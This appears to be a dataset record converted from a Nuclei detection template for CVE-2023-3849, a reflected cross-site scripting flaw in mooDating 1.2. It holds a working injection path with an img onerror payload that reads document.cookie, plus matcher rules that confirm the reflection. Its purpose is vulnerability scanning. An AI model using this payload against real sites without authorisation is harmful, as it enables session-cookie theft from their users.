# Slot: 0adb5dfced9bc937
## Domain
security/nuclei/medium

## Invariant
mooDating 1.2 - Cross-site scripting

## Context
tags: cve2023, cve, packetstorm, xss, unauth, moodating, moosocial, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2023/CVE-2023-3849.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/find-a-matchpksyk"><img%20src%3da%20onerror%3dalert(document.cookie)>s9a64?']

## Gate
- dsl part=body values=['status_code == 404', 'contains(content_type, "text/html")', 'contains(body, "><img src=a onerror=alert(document.cookie)>s9a64") && contains(body, "mooDating")'] cond=and

## Embedding
4+oI+BjyAvb0DBL7ChIQAP8XBAAOCwnv7wjw4wDXB/X7+gcO+Qf/EwsC8/vr2f4H/AYXAfwOBP0aBvcC9AXNGgoS+fXmEgIH8BYLFQzxAO3uBQT6DP3/Fhn9/voW+OP8DAf9f/L9APcdAePi9Aj2ABjiA+j3BxD+Af0W+QgO/Rf8B/cW/AoBCgEFDgIBBv3z+hLxG/zv+xPi/O8aBQn4FQ7sATIDy/4NBfrz8QDo9/EBCwAQDQH2GQL/+vwICuPq/gMIG/fzC+YkFgD+4fkD5goH/fsMAuz7/hsjAdgM5ocA/AT88QH/+QYeEv3YAwEQ7/4AAvn07/8FLREJ5gIEG9kHAQoI9wzt/QXkDO8I7xP3+wYBGgT/6fX//hn49+oFBwj0JgD5MAYH/fztBfYICPgFCfMK7+8d+PL36fQVCZf7Aw35/BXo0w8HEwLz/xYo+QX9BP5EEQME9xsFB+f7EAQFBvb5HvzaDvn//PUM+AzwAxDwExAP/vIB/A34GQXk

## Metadata
- source: marked
- severity: medium
